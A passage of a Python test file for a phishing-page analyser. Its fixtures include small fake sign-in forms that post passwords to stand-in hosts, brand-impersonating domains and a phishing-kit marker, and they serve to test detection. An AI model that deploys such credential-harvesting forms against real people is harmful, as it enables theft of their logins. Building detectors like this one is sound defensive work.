        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        result = subprocess.run([sys.executable, os.path.join(root, "scripts", "check_worktree_matches_index.py")],
                                cwd=root, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class PageHostTests(unittest.TestCase):
    """The address the page came from is evidence the bytes cannot carry."""

    PAGE = ('<html><head><title>Sign in</title></head><body><p>Please continue.</p>'
            '<form action="/x" method="post"><input name="email"></form></body></html>')

    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="cf-host-")
        self.case = Case(self.root)

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def _res(self, page_url):
        art = self.case.add_bytes(self.PAGE.encode(), source="memory", method="test", label="page")
        return analyze.score_and_verdict(analyze.analyse_document(self.case, art, self.PAGE,
                                                                  page_url=page_url))

    def _codes(self, res):
        return {f.code for f in res.findings}

    def test_a_host_carrying_a_brand_it_does_not_own_is_impersonation(self):
        res = self._res("https://secure-login-microsoft.xyz/a")
        self.assertIn("host-claims-brand", self._codes(res))
        self.assertGreaterEqual(res.score, 40, res.headline)

    def test_the_brand_owning_its_own_host_is_not_impersonation(self):
        res = self._res("https://login.microsoftonline.com/common/oauth2")
        self.assertNotIn("host-claims-brand", self._codes(res))
        self.assertNotIn("page-host-risky", self._codes(res))

    def test_a_disposable_tld_or_ip_literal_is_reported_on_its_own(self):
        self.assertIn("page-host-risky", self._codes(self._res("https://collect.example.xyz/a")))
        self.assertIn("page-host-risky", self._codes(self._res("http://203.0.113.9/a")))

    def test_a_hyphen_chain_alone_does_not_make_a_page_hostile(self):
        res = self._res("https://greenfield-community-garden.org/")
        self.assertIn("host-hyphen-chain", self._codes(res))
        self.assertLess(res.score, 40)

    def test_a_brand_inside_another_word_is_not_a_brand_in_the_host(self):
        res = self._res("https://pineapple.example/news")
        self.assertNotIn("host-claims-brand", self._codes(res))


class EncodingRecordTests(unittest.TestCase):
    """A page saved with a byte-order mark keeps a pack that verifies."""

    def test_a_bom_page_verifies_because_the_codec_is_recorded(self):
        root = tempfile.mkdtemp(prefix="cf-bom-")
        try:
            from chainfish import cli
            path = os.path.join(root, "bom.html")
            with open(path, "wb") as fh:
                fh.write(b"\xef\xbb\xbf" + b'<html><body><form action="https://collect.example/x" method="post">'
                         b'<input type="password" name="p"></form></body></html>')
            case_dir = os.path.join(root, "case")
            self.assertEqual(cli.main(["analyze", path, "--out", case_dir, "--quiet"]), 0)
            report = json.load(open(os.path.join(case_dir, "report.json"), encoding="utf-8"))
            self.assertEqual(report["case"]["encoding"], "utf-8-sig")
            from chainfish import verify
            ok, lines = verify.verify_case(case_dir)
            self.assertTrue(ok, "\n".join(lines))
        finally:
            shutil.rmtree(root, ignore_errors=True)


class LivePageTests(unittest.TestCase):
    """The served page is compared with this checkout, and an unverified fetch is undecided.

    Exit 3, not 0: a comparison that could not be made is not a comparison that agreed. The
    difference matters to a caller - a 0 here would let a wrapper that retries on "anything not
    0 or 1" skip the one state it most needs to look at.
    """

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_live.py")
    ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

    def _run(self, *args):
        import subprocess
        return subprocess.run([sys.executable, self.GUARD] + list(args),
                              cwd=self.ROOT, capture_output=True, text=True)

    def test_offline_is_unverified_and_undecided_not_a_pass(self):
        result = self._run("--offline")
        self.assertEqual(result.returncode, 3, result.stdout + result.stderr)
        self.assertIn("unverified", result.stdout)

    def test_a_served_copy_that_differs_from_the_eval_fails(self):
        root = tempfile.mkdtemp(prefix="cf-live-")
        try:
            for name in ("index.html", "facts.html"):
                shutil.copy(os.path.join(self.ROOT, "docs", name), os.path.join(root, name))
            path = os.path.join(root, "index.html")
            with open(path, encoding="utf-8") as fh:
                page = fh.read()
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(page.replace("10 of 29", "11 of 29", 1))
            import subprocess
            local = subprocess.run(["git", "-C", self.ROOT, "rev-parse", "HEAD"],
                                   capture_output=True, text=True).stdout.strip()
            result = self._run("--page-dir", root, "--deployed-sha", local)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("does not match this checkout", result.stdout + result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_deployment_record_behind_this_checkout_does_not_overrule_the_bytes(self):
        """The record is a hint, the bytes are the answer.

        This asserted 3 whenever the record disagreed with HEAD. ioctrace showed what that costs:
        its site served the commit's exact bytes while pages-build-deployment's list stopped three
        commits earlier, so a guard reading the record first reports a lag that does not exist. A
        page that matches this checkout is the committed page whatever the record says, and the
        record is named in the pass line rather than obeyed.
        """
        result = self._run("--deployed-sha", "0" * 40)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn("matches anyway", result.stdout)

    def test_a_deployment_record_behind_this_checkout_with_a_different_page_is_undecided(self):
        """Both disagreeing is the case the record is good for: it explains the difference."""
        root = tempfile.mkdtemp(prefix="cf-live-")
        try:
            for name in ("index.html", "facts.html"):
                shutil.copy(os.path.join(self.ROOT, "docs", name), os.path.join(root, name))
            path = os.path.join(root, "index.html")
            with open(path, encoding="utf-8") as fh:
                page = fh.read()
            with open(path, "w", encoding="utf-8") as fh:
                fh.write(page.replace("10 of 29", "11 of 29", 1))
            result = self._run("--page-dir", root, "--deployed-sha", "0" * 40)
            self.assertEqual(result.returncode, 3, result.stdout + result.stderr)
            self.assertIn("does not match this checkout either", result.stdout + result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)


class CommitIdentityTests(unittest.TestCase):
    """A clone that would commit as an agent fails before the commit exists."""

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_commit_identity.py")

    def _run(self, env_extra=None, *args):
        import subprocess
        env = dict(os.environ)
        env.update(env_extra or {})
        return subprocess.run([sys.executable, self.GUARD] + list(args),
                              env=env, capture_output=True, text=True)

    def test_the_fallback_identity_is_refused_before_a_commit_is_made(self):
        result = self._run({"GIT_AUTHOR_NAME": "Instinct Agent", "GIT_AUTHOR_EMAIL": "agent@instinct.com",
                            "GIT_COMMITTER_NAME": "Instinct Agent", "GIT_COMMITTER_EMAIL": "agent@instinct.com"},
                           "--staged-identity")
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("Instinct Agent", result.stderr)

    def test_the_real_identity_passes(self):
        # Passed explicitly, not read from whatever this machine happens to have: the
        # test is about the guard's rule, not about the ambient git config. A fresh
        # clone with no identity is supposed to fail here, and does.
        result = self._run({"GIT_AUTHOR_NAME": "Venkata Satya Samrudh Dwivedula",
                            "GIT_AUTHOR_EMAIL": "samrudhdwivedula12@gmail.com",
                            "GIT_COMMITTER_NAME": "Venkata Satya Samrudh Dwivedula",
                            "GIT_COMMITTER_EMAIL": "samrudhdwivedula12@gmail.com"},
                           "--staged-identity")
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class UserFacingNameTests(unittest.TestCase):
    """A page must not tell a reader an agent produced or holds the evidence."""

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_user_facing_names.py")

    def _tree(self, body):
        root = tempfile.mkdtemp(prefix="cf-names-")
        os.makedirs(os.path.join(root, "scripts"))
        os.makedirs(os.path.join(root, "docs"))
        shutil.copy(self.GUARD, os.path.join(root, "scripts"))
        shutil.copy(os.path.join(os.path.dirname(self.GUARD), "atomic_io.py"),
                    os.path.join(root, "scripts"))
        with open(os.path.join(root, "docs", "index.html"), "w", encoding="utf-8") as fh:
            fh.write("<html><body>%s</body></html>\n" % body)
        return root

    def _run(self, root):
        import subprocess
        return subprocess.run([sys.executable, os.path.join(root, "scripts",
                                                            "check_user_facing_names.py")],
                              cwd=root, capture_output=True, text=True)

    def test_an_agent_holding_the_key_fails(self):
        root = self._tree("Verified with an agent-held second key (the task agent).")
        try:
            result = self._run(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("names an agent", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_technical_use_of_bot_passes(self):
        root = self._tree("Credentials are posted to the Telegram bot API.")
        try:
            self.assertEqual(self._run(root).returncode, 0)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_this_repository_passes(self):
        import subprocess
        result = subprocess.run([sys.executable, self.GUARD], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class LimitsClaimTests(unittest.TestCase):
    """The README's honest limits, each held to the thing that makes it true."""

    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="cf-limits-")
        self.case = Case(self.root)

    def tearDown(self):
        shutil.rmtree(self.root, ignore_errors=True)

    def test_a_kit_marker_is_reported_as_a_lead_not_an_attribution(self):
        """A marker rule says a kit's name appears. It must not read as naming the group behind it."""
        html = ("<html><head><title>Sign in</title></head><body>"
                "<form method='post' action='/x'><input type='password' name='p'></form>"
                "<!-- built with 16shop --></body></html>")
        art = self.case.add_bytes(html.encode(), source="memory", method="test", label="page")
        res = analyze.analyse_document(self.case, art, html)
        markers = [f for f in res.findings if f.code.startswith("kit-")]
        self.assertTrue(markers, "the marker rule did not fire on a page carrying its string")
        for f in markers:
            text = (f.title + " " + f.why).lower()
            for attribution in ("group behind", "operated by", "attributed to", "belongs to"):
                self.assertNotIn(attribution, text,
                                 "a marker finding must not read as an attribution: %r" % f.why)
        rules = json.load(open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                                            "chainfish", "rules", "kits.json"), encoding="utf-8"))
        self.assertIn("a lead, not a family attribution", rules["note"].lower())
        self.assertEqual({r["kind"] for r in rules["rules"] if r["id"] in
                          {f.code for f in markers}}, {"marker"})

    def test_the_top_100k_finding_says_it_is_weak_on_its_own(self):
        """Absence from the list is not evidence, and the finding has to say so where it fires."""
        html = ("<html><head><title>Sign in</title></head><body>"
                "<form method='post' action='/x'><input type='password' name='p'></form></body></html>")
        art = self.case.add_bytes(html.encode(), source="memory", method="test", label="page")
        res = analyze.analyse_document(self.case, art, html, page_url="https://not-in-any-list.example/")
        hits = [f for f in res.findings if f.code == "host-not-common"]
        self.assertTrue(hits, "the top-100k finding did not fire on a host outside the list")
        why = hits[0].why.lower()
        self.assertIn("weak on its own", why)
        self.assertIn("legitimate small sites", why)


class PrivacyDisclosureTests(unittest.TestCase):
    def test_the_privacy_page_names_the_host_the_console_actually_contacts(self):
        """The console loads its Python runtime from a CDN, so the page contacts a third party.

        The privacy page said "no telemetry, no report is sent anywhere", which is true of what
        you analyse and silent about the CDN request. The disclosure is only worth having if it
        names the host the console really uses, so this reads the host out of the console and
        requires the privacy page to state it.
        """
        import re

        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        console = open(os.path.join(root, "docs", "console.html"), encoding="utf-8").read()
        hosts = set(re.findall(r"https://(cdn\.jsdelivr\.net|unpkg\.com|cdnjs\.cloudflare\.com)", console))
        self.assertTrue(hosts, "the console no longer loads its runtime from a CDN; update this test and the page")
        privacy = open(os.path.join(root, "docs", "privacy.html"), encoding="utf-8").read()
        for host in hosts:
            self.assertIn(host, privacy,
                          "the privacy page does not name %s, which the console contacts" % host)


class ConsoleEngineOriginTests(unittest.TestCase):
    """?engine= is how the console is tested against a checkout, and it is also a hole.

    The page loads a Python analyser from whatever ?engine= names and then runs it over the
    file a visitor chooses. Nothing stopped a link from naming another host, which would have
    made "the file never leaves the browser" false without touching a single fetch: the engine
    that reads the file would have been someone else's. The page now pins the parameter to its
    own origin, and these read that the pin is still there and still visible to the visitor.
    """

    def page(self):
        import re  # noqa: F401
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        return open(os.path.join(root, "docs", "console.html"), encoding="utf-8").read()

    def test_the_console_refuses_an_engine_url_from_another_origin(self):
        import re

        page = self.page()
        self.assertEqual(page.count('URLSearchParams(location.search).get("engine")'), 1,
                         "the engine parameter is read outside engineBase(); pin it in one place")
        self.assertIn("new URL(asked, location.href)", page,
                      "the engine parameter is no longer resolved against this page's own URL")
        self.assertIn("resolved.origin !== location.origin", page,
                      "the engine parameter is no longer compared with this page's origin")
        self.assertRegex(page, r"var base = engineBase\(\);",
                         "boot() no longer takes its base from the guarded function")

    def test_the_refusal_tells_the_visitor_nothing_was_read(self):
        """A silent fallback would leave a tester wondering and a visitor unserved."""
        page = self.page()
        self.assertIn("refused: this link points the analyser at another host", page)
        self.assertIn("Nothing was loaded and nothing was read", page)


class ConsoleRefusedInputTests(unittest.TestCase):
    """The console must show the tool's refusal, not a traceback about a case that was never written.

    An empty file is the smallest thing a stranger can hand it, and the CLI answers it in one
    line: "is empty (0 bytes): there is nothing to analyse". The console read the case manifest
    unconditionally afterwards, so that one line reached the visitor as a PythonError traceback
    ending in FileNotFoundError for a manifest the tool had deliberately not written. Found by
    driving the served page in a browser with five odd files, not by reading it.
    """

    def test_the_cli_refuses_an_empty_file_and_writes_no_case(self):
        import contextlib
        import io
        import tempfile
        from chainfish import cli

        root = tempfile.mkdtemp(prefix="cf-empty-")
        empty = os.path.join(root, "empty.html")
        open(empty, "wb").close()
        out = os.path.join(root, "case")
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            code = cli.main(["analyze", empty, "--out", out])
        self.assertNotEqual(code, 0, "an empty file must not be analysed as if it had bytes")
        self.assertIn("is empty", buf.getvalue())
        self.assertFalse(os.path.exists(os.path.join(out, "manifest.json")),
                         "a refused input must not leave a case manifest behind")

    def test_the_console_does_not_read_a_case_it_did_not_write(self):
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        page = open(os.path.join(root, "docs", "console.html"), encoding="utf-8").read()
        self.assertIn("if not os.path.exists(manifest):", page,
                      "the console reads the manifest without checking the tool wrote one")
        self.assertLess(page.index("os.path.exists(manifest)"), page.index("json.load(open(manifest))"),
                        "the existence check must come before the read it guards")


class ConsoleFixtureTests(unittest.TestCase):
    """Every console row says whether it can be rebuilt, and the ones that can are."""

    def test_the_windows_1252_page_is_rebuilt_byte_for_byte(self):
        import hashlib
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "eval"))
        import console_fixtures
        root = tempfile.mkdtemp(prefix="cf-fixture-")
        try:
            written = console_fixtures.build(root)
            digest = hashlib.sha256(open(os.path.join(root, "kit-cp1252.html"), "rb").read()).hexdigest()
            self.assertEqual(digest, written["kit-cp1252.html"])
            self.assertEqual(digest, console_fixtures.CP1252_SHA)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_every_console_row_says_whether_it_is_reproducible(self):
        path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                            "eval", "console-inputs.json")
        rows = json.load(open(path, encoding="utf-8"))["runs"]
        for row in rows:
            self.assertIn("reproducible", row, row["input"][:40])
            self.assertTrue(row.get("source"), row["input"][:40])
        self.assertFalse(all(row["reproducible"] for row in rows),
                         "if every row is reproducible, say how the live login page is")


class PaletteTests(unittest.TestCase):
    """A page cannot declare one palette and render another."""

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_palette.py")

    def _tree(self, body):
        root = tempfile.mkdtemp(prefix="cf-palette-")
        os.makedirs(os.path.join(root, "scripts"))
        os.makedirs(os.path.join(root, "docs"))
        shutil.copy(self.GUARD, os.path.join(root, "scripts"))
        shutil.copy(os.path.join(os.path.dirname(self.GUARD), "atomic_io.py"),
                    os.path.join(root, "scripts"))
        with open(os.path.join(root, "docs", "index.html"), "w", encoding="utf-8") as fh:
            fh.write("<html><head><style>%s</style></head><body>x</body></html>\n" % body)
        return root

    def _run(self, root):
        import subprocess
        return subprocess.run([sys.executable, os.path.join(root, "scripts", "check_palette.py")],
                              cwd=root, capture_output=True, text=True)

    def test_a_second_root_block_fails(self):
        root = self._tree(":root{--bg:#f5f5f3;--accent:#B3261E;--fg:#1b1e22}"
                          ":root{--bg:#e9f0ec;--accent:#6f5010;--fg:#0f201c}")
        try:
            result = self._run(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("silently wins", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_colour_from_an_older_palette_fails(self):
        root = self._tree(":root{--bg:#f5f5f3;--accent:#B3261E;--fg:#1b1e22}a{color:#0b5fff}")
        try:
            result = self._run(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("#0b5fff", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_the_assigned_palette_passes(self):
        root = self._tree(":root{--bg:#f5f5f3;--accent:#B3261E;--fg:#1b1e22}a{color:var(--accent)}")
        try:
            self.assertEqual(self._run(root).returncode, 0)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_this_repository_passes(self):
        import subprocess
        result = subprocess.run([sys.executable, self.GUARD], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class PublishedRunTests(unittest.TestCase):
    """The console shows a real verdict before its engine loads, and the copy cannot rot."""

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_published_embed.py")

    def test_the_console_copy_matches_the_committed_demo_run(self):
        import subprocess
        result = subprocess.run([sys.executable, self.GUARD], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)

    def test_the_guard_fails_when_the_copy_drifts(self):
        import subprocess
        root = tempfile.mkdtemp(prefix="cf-embed-")
        try:
            os.makedirs(os.path.join(root, "scripts"))
            os.makedirs(os.path.join(root, "docs"))
            os.makedirs(os.path.join(root, "eval"))
            for name in ("embed_published_run.py", "check_published_embed.py", "atomic_io.py"):
                shutil.copy(os.path.join(os.path.dirname(self.GUARD), name),
                            os.path.join(root, "scripts", name))
            page = os.path.join(root, "docs", "console.html")
            with open(page, "w", encoding="utf-8") as fh:
                fh.write('<script id="published-run" type="application/json">'
                         '{"cases": {"malicious": {"verdict": "malicious", "score": 1}}}</script>')
            with open(os.path.join(root, "eval", "demo-run.json"), "w", encoding="utf-8") as fh:
                json.dump({"generated": "x", "cases": [{"key": "malicious", "input": "a", "page_url": None,
                                                        "verdict": "malicious", "score": 100,
                                                        "sha256": "0" * 64, "verify": "PASS",
                                                        "verify_checks": 5, "findings": []}]}, fh)
            result = subprocess.run([sys.executable, os.path.join(root, "scripts", "check_published_embed.py")],
                                    cwd=root, capture_output=True, text=True)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("eval/demo-run.json says", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)


class ResultsConsistencyTests(unittest.TestCase):
    """A measurement file cannot disagree with its own rows."""

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_results_consistency.py")

    def _tree(self, results):
        root = tempfile.mkdtemp(prefix="cf-results-")
        try:
            os.makedirs(os.path.join(root, "scripts"))
            os.makedirs(os.path.join(root, "eval"))
            shutil.copy(self.GUARD, os.path.join(root, "scripts"))
            shutil.copy(os.path.join(os.path.dirname(self.GUARD), "atomic_io.py"),
                        os.path.join(root, "scripts"))
            with open(os.path.join(root, "eval", "results.json"), "w", encoding="utf-8") as fh:
                json.dump(results, fh)
            import subprocess
            return root, subprocess.run([sys.executable, os.path.join(root, "scripts",
                                                                     "check_results_consistency.py")],
                                        cwd=root, capture_output=True, text=True)
        finally:
            pass

    def _row(self, detected, sha="0" * 64):
        case = {"verdict": "malicious" if detected else "no-signal",
                "score": 100 if detected else 0, "harvest_form": detected, "verify_ok": True}
        return {"sha256": sha, "chainfish": dict(case), "chainfish_with_url": dict(case)}

    def test_a_summary_that_disagrees_with_its_rows_fails(self):
        root, result = self._tree({"kits": {"n": 2, "chainfish_harvest_detected": 2, "chainfish_verify_pass": 2},
                                   "kit_rows": [self._row(True, "a" * 64), self._row(False, "b" * 64)]})
        try:
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("kit_rows", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_consistent_file_passes(self):
        root, result = self._tree({"kits": {"n": 2, "chainfish_harvest_detected": 1, "chainfish_verify_pass": 2},
                                   "kit_rows": [self._row(True, "a" * 64), self._row(False, "b" * 64)]})
        try:
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_this_repository_passes(self):
        import subprocess
        result = subprocess.run([sys.executable, self.GUARD], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class ResultsConsistencyDirectionTests(unittest.TestCase):
    """Both directions: a row the manifest does not pin, and a pin with no row."""

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_results_consistency.py")

    def _run(self, results, manifest=None, thresholds=None):
        root = tempfile.mkdtemp(prefix="cf-rc-")
        try:
            os.makedirs(os.path.join(root, "scripts"))
            os.makedirs(os.path.join(root, "eval"))
            shutil.copy(self.GUARD, os.path.join(root, "scripts"))
            shutil.copy(os.path.join(os.path.dirname(self.GUARD), "atomic_io.py"),
                        os.path.join(root, "scripts"))
            for name, payload in (("results.json", results), ("corpus-manifest.json", manifest),
                                  ("thresholds.json", thresholds)):
                if payload is None:
                    continue
                with open(os.path.join(root, "eval", name), "w", encoding="utf-8") as fh:
                    json.dump(payload, fh)
            import subprocess
            return subprocess.run([sys.executable, os.path.join(root, "scripts",
                                                                "check_results_consistency.py")],
                                  cwd=root, capture_output=True, text=True)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def _row(self, sha, detected=True, score=100):
        return {"sha256": sha, "kit": "k",
                "chainfish": {"verdict": "malicious" if detected else "no-signal", "score": score,
                              "harvest_form": detected, "verify_ok": True},
                "chainfish_with_url": {"verdict": "malicious", "score": 100, "harvest_form": True, "verify_ok": True}}

    def test_a_row_the_manifest_does_not_pin_fails(self):
        result = self._run({"kits": {"n": 1, "chainfish_harvest_detected": 1}, "kit_rows": [self._row("a" * 64)]},
                           manifest={"kits": [{"sha256": "b" * 64}]})
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("does not pin", result.stderr)

    def test_a_pinned_file_with_no_row_fails(self):
        result = self._run({"kits": {"n": 0}, "kit_rows": []},
                           manifest={"kits": [{"sha256": "b" * 64}]})
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("no row measured it", result.stderr)

    def test_an_undeclared_duplicate_fails(self):
        row = self._row("a" * 64)
        result = self._run({"kits": {"n": 2, "chainfish_harvest_detected": 2}, "kit_rows": [row, dict(row)]},
                           manifest={"kits": [{"sha256": "a" * 64}]})
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("duplicate byte set", result.stderr)

    def test_a_derived_curve_that_disagrees_with_the_rows_fails(self):
        result = self._run({"kits": {"n": 1, "chainfish_harvest_detected": 1}, "kit_rows": [self._row("a" * 64, score=100)]},
                           manifest={"kits": [{"sha256": "a" * 64}]},
                           thresholds={"rows": [{"threshold": 40, "kits_flagged": 0, "kits_n": 1,
                                                 "kits_pct": 0.0, "legit_flagged": 0, "legit_n": 0, "legit_pct": 0.0}]})
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("the rows give", result.stderr)

    def test_a_row_without_a_verdict_fails(self):
        result = self._run({"kits": {"n": 1}, "kit_rows": [{"sha256": "a" * 64, "kit": "k", "chainfish": {}}]},
                           manifest={"kits": [{"sha256": "a" * 64}]})
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("no count can be derived", result.stderr)


class CiParityTests(unittest.TestCase):
    """CI cannot run a check that the local runner never runs."""

    GUARD = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                         "scripts", "check_ci_parity.py")

    def test_this_repository_has_no_invisible_check(self):
        import subprocess
        result = subprocess.run([sys.executable, self.GUARD], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn("0 declared", result.stdout)

    def _tree(self, workflow, script="sync_widgets.py", declare=None):
        root = tempfile.mkdtemp(prefix="cf-parity-")
        try:
            for folder in ("scripts", ".github/workflows", "tests"):
                os.makedirs(os.path.join(root, folder))
            for name in ("check_ci_parity.py", "check_all.py"):
                shutil.copy(os.path.join(os.path.dirname(self.GUARD), name),
                            os.path.join(root, "scripts", name))
            config = {"expected_guards": 1, "ci_parity_exceptions": declare or {}}
            with open(os.path.join(root, "scripts", "check_all.json"), "w", encoding="utf-8") as fh:
                json.dump(config, fh)
            with open(os.path.join(root, "scripts", script), "w", encoding="utf-8") as fh:
                fh.write('#!/usr/bin/env python3\nprint("noop")\n')
            with open(os.path.join(root, ".github", "workflows", "t.yml"), "w", encoding="utf-8") as fh:
                fh.write(workflow)
            import subprocess
            return root, subprocess.run([sys.executable, os.path.join(root, "scripts", "check_ci_parity.py")],
                                        cwd=root, capture_output=True, text=True)
        finally:
            pass

    def test_a_check_ci_runs_and_the_runner_does_not_fails(self):
        root, result = self._tree("name: t\njobs:\n  a:\n    steps:\n"
                                  "      - run: python3 scripts/sync_widgets.py --check\n")
        try:
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("UNACCOUNTED sync_widgets", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_declaration_with_a_reason_passes_and_a_thin_one_fails(self):
        workflow = "name: t\njobs:\n  a:\n    steps:\n      - run: python3 scripts/sync_widgets.py --check\n"
        root, result = self._tree(workflow, declare={
            "sync_widgets": "the runner cannot run it: it needs a network fetch this repo does not do"})
        try:
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)
        root, result = self._tree(workflow, declare={"sync_widgets": "later"})
        try:
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("THIN sync_widgets", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)


class FiguresTests(unittest.TestCase):
    """A published figure is derived from its file, not typed and not pinned to a commit."""

    REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    GUARD = os.path.join(REPO, "scripts", "render_figures.py")

    def test_every_published_figure_matches_the_file_that_owns_it(self):
        import subprocess
        result = subprocess.run([sys.executable, self.GUARD, "--check"],
                                capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)

    def _tree(self):
        """A copy of the repository just large enough for the guard to run in."""
        root = tempfile.mkdtemp(prefix="cf-figures-")
        for folder in ("scripts", "eval", "docs", "chainfish"):
            os.makedirs(os.path.join(root, folder))
        shutil.copy(self.GUARD, os.path.join(root, "scripts"))
        shutil.copy(os.path.join(os.path.dirname(self.GUARD), "atomic_io.py"),
                    os.path.join(root, "scripts"))
        shutil.copy(os.path.join(self.REPO, "chainfish", "__init__.py"),
                    os.path.join(root, "chainfish", "__init__.py"))
        for name in ("results.json", "phreshphish.json", "custody.json", "thresholds.json"):
            shutil.copy(os.path.join(self.REPO, "eval", name), os.path.join(root, "eval", name))
        shutil.copy(os.path.join(self.REPO, "docs", "facts.html"),
                    os.path.join(root, "docs", "facts.html"))
        os.makedirs(os.path.join(root, "results"))
        self.published = os.path.join(root, "results", "figures.json")
        shutil.copy(os.path.join(self.REPO, "results", "figures.json"), self.published)
        return root

    def _edit(self, change):
        with open(self.published, encoding="utf-8") as fh:
            data = json.load(fh)
        change(data)
        with open(self.published, "w", encoding="utf-8") as fh:
            json.dump(data, fh)

    def _check(self, root):
        import subprocess
        return subprocess.run([sys.executable, os.path.join(root, "scripts", "render_figures.py"),
                               "--check"], cwd=root, capture_output=True, text=True)

    def test_a_value_off_by_one_fails_and_names_the_file_and_key(self):
        """The overmatch case: 18,826 published against 18,825 measured."""
        root = self._tree()
        try:
            def change(data):
                for figure in data["figures"]:
                    if figure["name"] == "kit pages detected without a URL":
                        figure["value"] = "11 of 29 (34.5%)"
            self._edit(change)
            result = self._check(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("publishes 11 of 29", result.stderr)
            self.assertIn("kits.chainfish_harvest_detected", result.stderr)
            self.assertIn("says 10 of 29", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_figure_pointed_at_the_wrong_key_fails(self):
        root = self._tree()
        try:
            def change(data):
                for figure in data["figures"]:
                    if figure["name"] == "real login pages flagged without a URL":
                        figure["keys"] = ["legit.chainfish_verify_pass", "legit.n"]
            self._edit(change)
            result = self._check(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            # The corpus size is a moving number now that the snapshot is re-taken, so the case
            # asserts the key the wrong mapping resolves to rather than a count that will change.
            self.assertIn("legit.chainfish_verify_pass, legit.n", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_hub_label_moved_to_the_wrong_entry_fails(self):
        """A label is a mapping, and a wrong mapping is worse than a missing one."""
        root = self._tree()
        try:
            def change(data):
                for figure in data["figures"]:
                    if figure["name"] == "benign samples verifying end to end":
                        figure["hub_name"] = "Kit samples verified"
            self._edit(change)
            result = self._check(root)
            self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
            self.assertIn("hub label", result.stderr)
            self.assertIn("two figures claim the hub label", result.stderr)
        finally:
            shutil.rmtree(root, ignore_errors=True)

    def test_a_threshold_row_that_moves_fails_instead_of_publishing_the_next_band(self):
        """The threshold figures name their row by index, so a reordering must be red."""
        root = self._tree()
        try:
            path = os.path.join(root, "eval", "thresholds.json")
            with open(path, encoding="utf-8") as fh:
                data = json.load(fh)
